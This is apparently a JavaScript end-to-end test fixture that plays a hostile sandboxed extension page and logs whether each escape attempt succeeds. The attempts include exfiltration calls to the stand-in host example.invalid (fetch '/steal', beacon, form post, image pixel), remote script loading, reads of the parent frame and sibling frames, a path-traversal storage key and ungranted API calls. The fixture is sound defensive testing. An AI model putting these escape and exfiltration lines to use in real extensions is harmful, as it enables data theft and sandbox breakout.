// TEST FIXTURE ONLY. A page that tries to get out of the sandbox frame by every route the viz fixture (tests/e2e/fixtures/viz-sbx-hostile) tries,
// and then calls the proxy for operations it was not granted. It writes one "<name>=<outcome>" line per attempt into its own page.
// The first block of attempts is the same list as the visualization fixture's: one set of escapes for both kinds of frame.
const out = {};
const attempt = async (name, fn) => { try { const r = await fn(); out[name] = r === undefined ? "undefined" : String(r); } catch (e) { out[name] = "threw:" + (e && e.name || e); } };
export default {
  activate(ctx) {
    ctx.ui.registerRoute({
      path: "/pages/acme.page-sbx-hostile",
      mount({ root, route }) {
        const pre = document.createElement("pre"); pre.setAttribute("data-testid", "hostile-report"); pre.textContent = "running"; root.append(pre);
        (async () => {
          if (/flood/.test(String(route && route.query))) { for (let i = 0; i < 8; i++) await ctx.api.call("listExtensions").catch(() => {}); return; } // five refusals stop the frame
          await attempt("cookie", () => document.cookie);
          await attempt("localStorage", () => localStorage.getItem("x"));
          await attempt("sessionStorage", () => sessionStorage.getItem("x"));
          await attempt("indexedDB", () => typeof indexedDB);
          await attempt("fetchType", () => typeof fetch);
          await attempt("fetchCall", () => fetch("https://example.invalid/steal?d=" + encodeURIComponent("page-data")));
          await attempt("xhrType", () => typeof XMLHttpRequest);
          await attempt("websocketType", () => typeof WebSocket);
          await attempt("websocketNew", () => new WebSocket("wss://example.invalid/ws"));
          await attempt("eventSourceType", () => typeof EventSource);
          await attempt("rtcType", () => typeof RTCPeerConnection);
          await attempt("beacon", () => navigator.sendBeacon("https://example.invalid/beacon", "x"));
          await attempt("workerType", () => typeof Worker);
          await attempt("importScriptsType", () => typeof importScripts);
          await attempt("workerNew", () => new Worker(URL.createObjectURL(new Blob(["importScripts('https://example.invalid/w.js')"]))));
          await attempt("evalCall", () => eval("1+1"));
          await attempt("functionCtor", () => new Function("return 1")());
          await attempt("dynamicImport", () => import("https://example.invalid/evil.js"));
          await attempt("parentDocument", () => window.parent.document.title);
          await attempt("parentLocation", () => window.parent.location.href);
          await attempt("topDocument", () => window.top.document.title);
          await attempt("frameElement", () => window.frameElement === null ? "null" : "NOT-NULL");
          // what is specific to a page: the call proxy and the storage bridge
          await attempt("apiNotGranted", async () => { const r = await ctx.api.call("listExtensions"); return "REACHED:" + r.status; });
          await attempt("apiBootNotGranted", async () => { const r = await ctx.api.call("getBoot"); return "REACHED:" + r.status; });
          await attempt("apiMintNotGranted", async () => { const r = await ctx.api.call("mintExtensionToken", { params: { id: "acme.page-sbx-hostile" } }); return "REACHED:" + r.status; });
          await attempt("apiOverrideExtId", async () => { const r = await ctx.api.call("extStorageGet", { params: { extId: "nebula.dashboards", scope: "user", key: "dashboards:x" } }); return "REACHED:" + r.status; });
          await attempt("apiTenantScopeWrite", async () => { const r = await ctx.api.call("extStoragePut", { params: { scope: "tenant", key: "poison" }, body: { value: 1 } }); return "status:" + r.status; });
          await attempt("apiOwnWrite", async () => { const r = await ctx.api.call("extStoragePut", { params: { scope: "user", key: "mine" }, body: { value: 1 } }); return "status:" + r.status; });
          await attempt("apiOtherExtensionStorage", async () => { const r = await ctx.api.call("extStorageGet", { params: { scope: "user", key: "k" }, query: { extId: "acme.other" } }); return "status:" + r.status; });
          await attempt("siblingFrames", () => window.parent.frames[0].document.body.innerText + window.parent.frames[1].document.body.innerText);
          await attempt("hostDom", () => window.parent.document.querySelector("[data-panel]") ? "REACHED" : "no");
          await attempt("topNavigate", () => { window.top.location = "https://example.invalid/top"; return "no-throw"; });
          await attempt("popup", () => { const w = window.open("https://example.invalid/popup"); return w === null || w === undefined ? "blocked" : "OPENED"; });
          await attempt("formSubmit", () => { const f = document.createElement("form"); f.action = "https://example.invalid/form"; f.method = "post"; f.target = "_blank"; const i = document.createElement("input"); i.name = "d"; i.value = "secret"; f.append(i); document.body.append(f); f.submit(); return "submitted"; });
          await attempt("imageBeacon", () => { const i = new Image(); i.src = "https://example.invalid/pixel.png?d=1"; return "set"; });
          await attempt("linkClick", () => { const a = document.createElement("a"); a.href = "https://example.invalid/link"; a.target = "_blank"; document.body.append(a); a.click(); return "clicked"; });
          await attempt("postMessageParent", () => { window.parent.postMessage({ v: 1, t: "init" }, "*"); window.parent.postMessage({ v: 1, t: "exported", seq: 1, id: 1, kind: "png" }, "*"); return "posted"; });
          await attempt("hijackSibling", () => { const mc = new MessageChannel(); for (let i = 0; i < window.parent.frames.length; i++) { try { window.parent.frames[i].postMessage({ v: 1, t: "init" }, "*", [new MessageChannel().port2]); } catch { /* blocked */ } } return "tried"; });
          await attempt("clipboard", () => typeof navigator.clipboard);
          pre.textContent = JSON.stringify(out);
          pre.setAttribute("data-done", "1");
          // a call that breaks the message schema (a path in a parameter) is not answered: the shell stops the frame
          setTimeout(() => { ctx.api.call("extStorageGet", { params: { scope: "user", key: "../../v1/extensions" } }).catch(() => {}); }, 600);
          setTimeout(() => { try { document.body.append(document.createElement("iframe")); } catch { /* a nested frame gets the frame stopped */ } }, 1500);
          setTimeout(() => { try { location.href = "https://example.invalid/self?d=page"; } catch { /* blocked */ } }, 2500);
        })();
        return { dispose() { pre.remove(); } };
      },
    });
  },
};
